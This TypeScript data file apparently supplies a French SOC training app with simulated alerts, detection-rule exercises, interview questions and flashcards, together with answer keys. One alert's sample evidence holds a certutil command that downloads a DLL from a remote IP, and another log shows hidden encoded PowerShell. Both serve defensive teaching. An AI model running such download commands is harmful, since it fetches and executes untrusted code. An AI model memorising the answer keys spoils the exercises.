import {
  NightShiftAlert,
  DetectionChallenge,
  InterviewQuestion,
  FlashcardItem
} from '../types/soc';

export const NIGHT_SHIFT_ALERTS: NightShiftAlert[] = [
  {
    id: 'shift-01',
    ticketCode: 'INC-N01',
    arrivalOffsetSec: 0,
    slaMinutes: 5,
    severity: 'HIGH',
    title: 'Scan de ports interne détecté depuis SRV-QUALYS-01',
    sourceTool: 'SIEM',
    hostOrAccount: 'SRV-QUALYS-01 (10.10.0.45)',
    srcIp: '10.10.0.45',
    rawEvidence:
      '02:04:11 UTC | Firewall-Core | SRC=10.10.0.45 -> DST=10.20.0.0/24 | Ports: 22,80,443,445,3389 | Action=ALLOW | Count=1420 SYN/min',
    contextNote:
      'CMDB / Change Management : Ticket CHG-2026-8812 approuvé — Scan vulnérabilités hebdomadaire Qualys planifié jeudi 02h00–04h00 UTC depuis 10.10.0.45.',
    correctAction: 'close_bp',
    explanation:
      'Bénin Positif (BP) : la sonde a bien détecté un scan réel, mais l’IP source 10.10.0.45 correspond au scanner Qualys officiel couvert par le ticket de changement CHG-2026-8812.'
  },
  {
    id: 'shift-02',
    ticketCode: 'INC-N02',
    arrivalOffsetSec: 3,
    slaMinutes: 5,
    severity: 'CRITICAL',
    title: 'Exécution certutil.exe téléchargeant un binaire distant sur WKSTN-COMPTA-12',
    sourceTool: 'EDR',
    hostOrAccount: 'WKSTN-COMPTA-12 / CORP\\n.roussel',
    srcIp: '10.20.4.112',
    rawEvidence:
      '02:09:44 UTC | Sysmon Event 1 | Parent: explorer.exe -> cmd.exe -> certutil.exe -urlcache -split -f http://91.215.85.19/update.dll C:\\Users\\Public\\u.dll',
    contextNote:
      'Aucun ticket de maintenance en cours à 02h09. L’utilisatrice n.roussel est en congés jusqu’au 8 décembre selon l’annuaire RH.',
    correctAction: 'escalate_l2',
    explanation:
      'Vrai Positif critique : détournement de LOLBin (certutil -urlcache) hors horaires ouvrés sur le compte d’une utilisatrice en congés. Isolation EDR + escalade L2 immédiate.'
  },
  {
    id: 'shift-03',
    ticketCode: 'INC-N03',
    arrivalOffsetSec: 8,
    slaMinutes: 10,
    severity: 'MEDIUM',
    title: 'Alerte SQL Injection sur formulaire de recherche interne',
    sourceTool: 'SIEM',
    hostOrAccount: 'WAF-PROD-02 / intranet.corp.fr',
    srcIp: '10.20.1.88',
    rawEvidence:
      '02:11:05 UTC | WAF | URI="/wiki/search?q=Select+from+guide+L%27Or%C3%A9al" | Rule: OWASP-942100 | User-Agent: Mozilla/5.0 Chrome/131',
    contextNote:
      'Un employé de permanence recherche une documentation contenant les mots "Select" et "from" + une apostrophe dans le wiki interne.',
    correctAction: 'close_fp',
    explanation:
      'Faux Positif (FP) : déclenchement naïf de la règle WAF sur des mots anglais courants ("Select", "from") et une apostrophe française ("L’Oréal"). Aucun opérateur SQL malveillant.'
  },
  {
    id: 'shift-04',
    ticketCode: 'INC-N04',
    arrivalOffsetSec: 14,
    slaMinutes: 5,
    severity: 'CRITICAL',
    title: 'Nouvelle application OAuth à privilèges Mail.ReadWrite accordée dans Entra ID',
    sourceTool: 'Entra ID',
    hostOrAccount: 'm.delorme@entreprise-corp.fr',
    srcIp: '185.220.102.241',
    rawEvidence:
      '02:14:22 UTC | EntraID Audit | Operation: Consent to application | AppName: "PDF-Invoice-Viewer-Cloud" (Unverified Publisher) | Permissions: Mail.ReadWrite, Files.Read.All | IP: 185.220.102.241 (Tor Exit Node)',
    contextNote:
      'L’application n’est pas vérifiée par Microsoft et le consentement provient d’un nœud de sortie Tor.',
    correctAction: 'escalate_l2',
    explanation:
      'Vrai Positif critique (Illicit Consent Grant / OAuth Phishing) : l’attaquant dispose désormais d’un accès persistant aux emails et OneDrive même si le mot de passe est changé. Révocation OAuth + escalade L2.'
  },
  {
    id: 'shift-05',
    ticketCode: 'INC-N05',
    arrivalOffsetSec: 20,
    slaMinutes: 10,
    severity: 'MEDIUM',
    title: '5 échecs de connexion Windows (4625) puis 1 succès (4624) en 20 secondes',
    sourceTool: 'SIEM',
    hostOrAccount: 'WKSTN-OPS-03 / CORP\\l.morel',
    srcIp: '10.20.3.21',
    rawEvidence:
      '02:16:01–02:16:18 UTC | DC-CORP-01 | 5x Event 4625 (LogonType 2 Interactive) puis 1x Event 4624 depuis le poste habituel WKSTN-OPS-03. Mot de passe expiré renouvelé la veille.',
    contextNote:
      'LogonType 2 = clavier physique local sur le poste attitré de l’astreinte nocturne, juste après son changement obligatoire de mot de passe.',
    correctAction: 'close_fp',
    explanation:
      'Faux Positif (FP) : faute de frappe locale (LogonType 2) après changement de mot de passe, immédiatement suivie d’une connexion légitime sur le poste habituel.'
  },
  {
    id: 'shift-06',
    ticketCode: 'INC-N06',
    arrivalOffsetSec: 26,
    slaMinutes: 5,
    severity: 'HIGH',
    title: 'Appel API AWS CloudTrail StopLogging détecté sur compte DevSecOps',
    sourceTool: 'CloudTrail',
    hostOrAccount: 'IAM User: dev-legacy-ci',
    srcIp: '45.134.26.188',
    rawEvidence:
      '02:19:50 UTC | CloudTrail | eventName=StopLogging | trailName=org-security-audit-trail | accessKeyId=AKIA9981LEGACY | sourceIP=45.134.26.188 (VPS Offshore)',
    contextNote:
      'Aucune maintenance CloudTrail n’est jamais autorisée sur org-security-audit-trail.',
    correctAction: 'escalate_l2',
    explanation:
      'Vrai Positif critique (MITRE T1562.008 — Impair Defenses) : tentative directe d’aveuglement de la journalisation AWS depuis un VPS inconnu. Révocation immédiate de la clé IAM + escalade L2.'
  }
];

export const DETECTION_CHALLENGES: DetectionChallenge[] = [
  {
    id: 'det-kql-kerb',
    language: 'KQL',
    title: 'Détecter le Kerberoasting dans Microsoft Sentinel (KQL)',
    mitreId: 'T1558.003',
    difficulty: 'SOC L2',
    brief:
      'Écrivez une requête KQL sur la table SecurityEvent pour isoler uniquement les requêtes de tickets TGS (EventID 4769) utilisant le chiffrement faible RC4 (TicketEncryptionType == "0x17") tout en excluant les comptes machines se terminant par "$".',
    starterCode: `SecurityEvent
| where EventID == 4769
// Ajoutez les filtres TicketEncryptionType et exclusion des comptes machines ($)`,
    solutionExample: `SecurityEvent
| where EventID == 4769
| where TicketEncryptionType == "0x17"
| where TargetUserName !endswith "$"
| project TimeGenerated, Account, ServiceName, IpAddress`,
    sampleLogs: [
      {
        id: 'k1',
        isAttack: true,
        summary: 'EventID=4769 | ServiceName=svc_erp_db | TicketEncryptionType=0x17 | TargetUserName=j.renard',
        fields: { EventID: '4769', TicketEncryptionType: '0x17', TargetUserName: 'j.renard' }
      },
      {
        id: 'k2',
        isAttack: false,
        summary: 'EventID=4769 | ServiceName=krbtgt | TicketEncryptionType=0x12 (AES256) | TargetUserName=a.martin',
        fields: { EventID: '4769', TicketEncryptionType: '0x12', TargetUserName: 'a.martin' }
      },
      {
        id: 'k3',
        isAttack: false,
        summary: 'EventID=4769 | ServiceName=DC01$ | TicketEncryptionType=0x17 | TargetUserName=WKSTN-04$',
        fields: { EventID: '4769', TicketEncryptionType: '0x17', TargetUserName: 'WKSTN-04$' }
      }
    ],
    requiredTokens: ['4769', '0x17', '$'],
    mentorFeedbackSuccess:
      'Requête KQL propre : vous capturez le ticket RC4 suspect sur svc_erp_db tout en filtrant le bruit AES256 et les comptes machines ($).'
  },
  {
    id: 'det-spl-ps',
    language: 'SPL',
    title: 'Chasser les commandes PowerShell obfusquées dans Splunk (SPL)',
    mitreId: 'T1059.001',
    difficulty: 'SOC L1',
    brief:
      'Écrivez une recherche Splunk SPL dans index=sysmon ciblant EventCode=1 où le processus Image contient powershell.exe et la ligne de commande (CommandLine) utilise un encodage (-enc ou -EncodedCommand) avec fenêtre cachée (hidden).',
    starterCode: `index=sysmon EventCode=1
| search Image="*powershell.exe*"
// Ajoutez la détection des options -enc / hidden et un affichage table`,
    solutionExample: `index=sysmon EventCode=1 Image="*powershell.exe*" (CommandLine="*-enc*" OR CommandLine="*-EncodedCommand*") CommandLine="*hidden*"
| table _time, host, User, ParentImage, CommandLine`,
    sampleLogs: [
      {
        id: 's1',
        isAttack: true,
        summary: 'EventCode=1 | Image=powershell.exe | CommandLine=powershell.exe -W Hidden -enc SQBFAFgA...',
        fields: { EventCode: '1', Image: 'powershell.exe', CommandLine: '-W Hidden -enc SQBFAFgA...' }
      },
      {
        id: 's2',
        isAttack: false,
        summary: 'EventCode=1 | Image=powershell.exe | CommandLine=powershell.exe Get-Date',
        fields: { EventCode: '1', Image: 'powershell.exe', CommandLine: 'Get-Date' }
      },
      {
        id: 's3',
        isAttack: false,
        summary: 'EventCode=1 | Image=chrome.exe | CommandLine=chrome.exe --profile-directory=Default',
        fields: { EventCode: '1', Image: 'chrome.exe', CommandLine: '--profile-directory=Default' }
      }
    ],
    requiredTokens: ['powershell', 'commandline', 'enc', 'hidden'],
    mentorFeedbackSuccess:
      'Détection Splunk efficace : 100% des payloads encodés cachés capturés, zéro faux positif sur les scripts d’administration standards.'
  },
  {
    id: 'det-sigma-lsass',
    language: 'Sigma',
    title: 'Rédiger une règle Sigma de détection Dump Mémoire LSASS',
    mitreId: 'T1003.001',
    difficulty: 'SOC L2',
    brief:
      'Complétez la règle Sigma YAML pour détecter tout accès mémoire suspect (Sysmon EventID 10) visant le processus lsass.exe avec un masque GrantedAccess dangereux (ex: 0x1010 ou 0x1410) et une condition valide.',
    starterCode: `title: Suspicious LSASS Memory Access
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 10
    # Complétez TargetImage et GrantedAccess puis la condition`,
    solutionExample: `title: Suspicious LSASS Memory Access
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 10
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|contains:
      - '0x1010'
      - '0x1410'
  condition: selection`,
    sampleLogs: [
      {
        id: 'g1',
        isAttack: true,
        summary: 'Sysmon 10 | Source=procdump64.exe -> TargetImage=C:\\Windows\\System32\\lsass.exe | GrantedAccess=0x1010',
        fields: { EventID: '10', TargetImage: 'lsass.exe', GrantedAccess: '0x1010' }
      },
      {
        id: 'g2',
        isAttack: false,
        summary: 'Sysmon 10 | Source=svchost.exe -> TargetImage=C:\\Windows\\System32\\notepad.exe | GrantedAccess=0x1000',
        fields: { EventID: '10', TargetImage: 'notepad.exe', GrantedAccess: '0x1000' }
      }
    ],
    requiredTokens: ['lsass.exe', 'grantedaccess', '0x1010', 'condition:'],
    mentorFeedbackSuccess:
      'Règle Sigma portable validée : prête à être compilée vers Sentinel KQL, Splunk SPL ou Elastic EQL.'
  },
  {
    id: 'det-kql-entra',
    language: 'KQL',
    title: 'Détecter le Password Spraying dans Entra ID (SigninLogs KQL)',
    mitreId: 'T1110.003',
    difficulty: 'SOC L1',
    brief:
      'Écrivez une requête KQL sur SigninLogs qui filtre les échecs de mot de passe (ResultType == "50126"), agrège par IPAddress avec summarize dcount(UserPrincipalName) et lève une alerte dès qu’une même IP cible plus de 5 utilisateurs distincts.',
    starterCode: `SigninLogs
| where ResultType == "50126"
// Utilisez summarize dcount(UserPrincipalName) by IPAddress et un filtre > 5`,
    solutionExample: `SigninLogs
| where ResultType == "50126"
| summarize DistinctUsers = dcount(UserPrincipalName) by IPAddress
| where DistinctUsers > 5`,
    sampleLogs: [
      {
        id: 'e1',
        isAttack: true,
        summary: 'IP=103.149.28.19 | ResultType=50126 | 14 utilisateurs distincts ciblés en 2 minutes',
        fields: { ResultType: '50126', IPAddress: '103.149.28.19', DistinctUsers: '14' }
      },
      {
        id: 'e2',
        isAttack: false,
        summary: 'IP=82.64.18.102 | ResultType=50126 | 1 utilisateur (faute de frappe unique)',
        fields: { ResultType: '50126', IPAddress: '82.64.18.102', DistinctUsers: '1' }
      }
    ],
    requiredTokens: ['50126', 'summarize', 'dcount', 'ipaddress'],
    mentorFeedbackSuccess:
      'Excellente corrélation Entra ID : dcount(UserPrincipalName) par IPAddress est la base exacte d’une règle Password Spraying sans bruit.'
  }
];

export const INTERVIEW_QUESTIONS: InterviewQuestion[] = [
  {
    id: 'int-01',
    roleLevel: 'SOC L1',
    category: 'Triage & Méthodologie',
    timeLimitSec: 60,
    question:
      'Vous recevez simultanément 3 alertes : un scan Nmap interne sur un serveur de test, une alerte PowerShell -EncodedCommand sur le poste du DAF, et 4 échecs SSH depuis Internet sur un serveur bastion. Laquelle traitez-vous en PREMIER et pourquoi ?',
    followUpTrap: 'Le recruteur observe votre capacité à prioriser selon l’impact métier et la probabilité de compromission active.',
    options: [
      'Les 4 échecs SSH sur le bastion, car c’est une attaque venue d’Internet',
      'L’alerte PowerShell -EncodedCommand sur le poste du DAF, car elle indique une exécution active sur un compte VIP à fort impact métier',
      'Le scan Nmap interne, car il touche plusieurs ports',
      'Je traite les tickets strictement par ordre chronologique d’arrivée'
    ],
    correctIndex: 1,
    recruiterRubric:
      'Un analyste SOC priorise toujours l’exécution suspecte sur un poste sensible (compromission potentiellement déjà en cours) avant du bruit de scan ou 4 échecs bloqués en périphérie.'
  },
  {
    id: 'int-02',
    roleLevel: 'SOC L1',
    category: 'Réseau & Protocoles',
    timeLimitSec: 60,
    question:
      'Expliquez à un responsable SOC comment vous repérez un tunneling DNS (exfiltration de données par DNS) dans des logs DNS.',
    followUpTrap: 'Ne répondez pas simplement "il y a beaucoup de trafic sur le port 53".',
    options: [
      'Uniquement en vérifiant si le port 443 est fermé',
      'Par des requêtes très fréquentes vers un même domaine racine inhabituel contenant de longs sous-domaines à forte entropie (encodés en hex/Base32) et des enregistrements TXT/NULL anormaux',
      'En vérifiant si l’adresse MAC du routeur a changé',
      'Le tunneling DNS est impossible si HTTPS est activé'
    ],
    correctIndex: 1,
    recruiterRubric:
      'Réponse attendue en entretien : longueur anormale des sous-domaines, haute entropie (ex: 4a9f8c...evil.xyz), volume vers un domaine unique récent et usage massif de requêtes TXT/CNAME.'
  },
  {
    id: 'int-03',
    roleLevel: 'SOC L1',
    category: 'Phishing & Email',
    timeLimitSec: 60,
    question:
      'Un email passe le contrôle SPF=PASS et DKIM=PASS, mais un utilisateur le signale comme suspect. Peut-il quand même s’agir d’un phishing ?',
    followUpTrap: 'Piège classique : beaucoup de juniors croient que SPF+DKIM PASS = email légitime.',
    options: [
      'Non, SPF et DKIM PASS garantissent à 100% que l’email est sûr',
      'Oui : un attaquant peut utiliser un domaine typosquatté qu’il possède légitimement (avec son propre SPF/DKIM) ou envoyer le phishing depuis un compte fournisseur compromis',
      'Uniquement si le serveur mail tourne sous Linux',
      'Non, sauf si la pièce jointe est au format PDF'
    ],
    correctIndex: 1,
    recruiterRubric:
      'SPF/DKIM prouvent l’authenticité technique du domaine émetteur, PAS la bienveillance de l’expéditeur. Lookalike domains et comptes tiers compromis passent très souvent SPF/DKIM.'
  },
  {
    id: 'int-04',
    roleLevel: 'SOC L2',
    category: 'Active Directory & Incident Response',
    timeLimitSec: 75,
    question:
      'Vous confirmez qu’un attaquant a obtenu un accès Domain Admin et dumpé le hash NTLM du compte krbtgt. Quelle action est INDISPENSABLE pour l’éjecter définitivement ?',
    followUpTrap: 'Une seule rotation ne suffit pas — pourquoi ?',
    options: [
      'Changer uniquement le mot de passe du compte administrateur local',
      'Réinitialiser le mot de passe du compte krbtgt deux fois de suite en respectant un délai minimal entre les deux rotations (ex: > 10h) après avoir purgé la persistance',
      'Redémarrer les postes clients Windows 11',
      'Désactiver Kerberos et repasser tout le domaine en NTLMv1'
    ],
    correctIndex: 1,
    recruiterRubric:
      'Kerberos valide les tickets avec les deux derniers hashes krbtgt (N et N-1). Deux rotations espacées invalident tous les Golden Tickets forgés sans casser brutalement la production.'
  },
  {
    id: 'int-05',
    roleLevel: 'SOC L2',
    category: 'Forensic & Mémoire',
    timeLimitSec: 75,
    question:
      'Un serveur critique est en train de communiquer avec un C2 suspecté d’être un beacon Cobalt Strike injecté uniquement en mémoire. Le directeur IT vous demande de le débrancher immédiatement du secteur. Que répondez-vous ?',
    followUpTrap: 'Test de posture professionnelle face à la pression managériale.',
    options: [
      'J’obéis immédiatement et je coupe l’alimentation électrique',
      'Je recommande l’isolation réseau immédiate (EDR ou coupure port switch/VLAN) tout en laissant le serveur allumé afin de capturer la RAM volatile où réside le beacon et ses clés C2',
      'Je laisse le serveur connecté à Internet pendant 48h pour observer',
      'Je formate le disque dur directement'
    ],
    correctIndex: 1,
    recruiterRubric:
      'Excellente posture L2 : isoler le réseau stoppe le danger immédiatement sans détruire les preuves volatiles (Cobalt Strike en RAM).'
  },
  {
    id: 'int-06',
    roleLevel: 'SOC L2',
    category: 'Sécurité Cloud',
    timeLimitSec: 75,
    question:
      'Dans AWS, une alerte GuardDuty signale une clé IAM statique utilisée depuis une IP étrangère pour lancer 15 instances EC2 GPU (cryptojacking). Quelles sont vos 3 premières actions dans l’ordre ?',
    followUpTrap: 'Penser confinement identité, audit persistance et nettoyage compute.',
    options: [
      'Supprimer les instances EC2 d’abord sans toucher à la clé IAM',
      '1) Désactiver/révoquer la clé IAM compromise, 2) Auditer CloudTrail pour vérifier toute persistance (nouveaux users/roles/access keys), 3) Terminer les instances EC2 malveillantes et activer des garde-fous SCP/IAM',
      'Changer le nom du compte AWS',
      'Ouvrir un ticket de facturation sans couper les instances'
    ],
    correctIndex: 1,
    recruiterRubric:
      'Si vous tuez les instances EC2 avant de révoquer la clé IAM, le script de l’attaquant en relancera 15 autres dans la minute suivante.'
  }
];

export const FLASHCARD_DECK: FlashcardItem[] = [
  {
    id: 'fc-01',
    deck: 'Windows Event IDs',
    front: 'Windows Event ID 4624 vs 4625',
    back: '4624 = Connexion réussie · 4625 = Échec de connexion. Toujours vérifier le Logon Type (2=Local, 3=Réseau/SMB, 10=RDP).',
    mnemonic: '4 = Succès (4 lettres de OKAY), 5 = Échec.'
  },
  {
    id: 'fc-02',
    deck: 'Windows Event IDs',
    front: 'Windows Event ID 4769 (chiffrement 0x17)',
    back: 'Demande de ticket de service Kerberos (TGS). Si TicketEncryptionType = 0x17 (RC4) sur un compte SPN de service -> forte suspicion de Kerberoasting (T1558.003).',
    mnemonic: '4769 + 0x17 = Kerberoasting.'
  },
  {
    id: 'fc-03',
    deck: 'Windows Event IDs',
    front: 'Windows Event ID 7045 & 4698',
    back: '7045 = Nouveau service Windows installé (PsExec, persistance malware). 4698 = Nouvelle tâche planifiée créée.',
    mnemonic: '7045 = Service, 4698 = Tâche planifiée.'
  },
  {
    id: 'fc-04',
    deck: 'Windows Event IDs',
    front: 'Sysmon Event ID 1, 3 et 10',
    back: 'ID 1 = ProcessCreate (ParentImage + CommandLine) · ID 3 = NetworkConnect (processus -> IP/port) · ID 10 = ProcessAccess (ex: dump mémoire de lsass.exe).',
    mnemonic: '1=Process, 3=Réseau, 10=Accès mémoire LSASS.'
  },
  {
    id: 'fc-05',
    deck: 'Ports & Réseau',
    front: 'Ports critiques Active Directory & Windows : 88, 389/636, 445, 3389, 5985',
    back: '88=Kerberos · 389/636=LDAP/LDAPS · 445=SMB (mouvement latéral) · 3389=RDP · 5985/5986=WinRM.',
    mnemonic: '88 Kerberos, 445 SMB, 3389 RDP, 5985 WinRM.'
  },
  {
    id: 'fc-06',
    deck: 'Ports & Réseau',
    front: 'Plages d’adresses IP privées RFC 1918',
    back: '10.0.0.0/8 · 172.16.0.0/12 (172.16.x.x à 172.31.x.x) · 192.168.0.0/16. Toute autre IP standard est publique/externe.',
    mnemonic: '10 / 172.16-31 / 192.168 = Interne.'
  },
  {
    id: 'fc-07',
    deck: 'MITRE ATT&CK',
    front: 'T1566 · T1059.001 · T1003.001',
    back: 'T1566 = Phishing (Initial Access) · T1059.001 = PowerShell (Execution) · T1003.001 = LSASS Memory Dump (Credential Access).',
    mnemonic: 'Chaîne classique : Phish -> PowerShell -> LSASS.'
  },
  {
    id: 'fc-08',
    deck: 'MITRE ATT&CK',
    front: 'T1021.002 · T1562.008 · T1486',
    back: 'T1021.002 = SMB/Admin Shares (Lateral Movement) · T1562.008 = Disable Cloud Logs (Defense Evasion) · T1486 = Data Encrypted for Impact (Ransomware).',
    mnemonic: 'SMB -> Couper logs Cloud -> Ransomware.'
  },
  {
    id: 'fc-09',
    deck: 'Cloud AWS / Azure / GCP',
    front: 'SIEM / Threat Detection natif : AWS vs Azure vs GCP',
    back: 'AWS = CloudTrail (audit) + GuardDuty (menaces) · Azure = Microsoft Sentinel (SIEM/SOAR) + Defender for Cloud · GCP = Google SecOps (Chronicle) + Security Command Center.',
    mnemonic: 'AWS GuardDuty · Azure Sentinel · GCP SCC/SecOps.'
  },
  {
    id: 'fc-10',
    deck: 'Cloud AWS / Azure / GCP',
    front: 'Gestion des secrets & accès sans clé statique (AWS / Azure)',
    back: 'AWS = Rôles IAM (STS) + AWS Secrets Manager · Azure = Managed Identity (Entra ID) + Azure Key Vault. Toujours préférer au stockage de clés statiques.',
    mnemonic: 'Rôles IAM / Managed Identity = Zéro clé en dur.'
  }
];
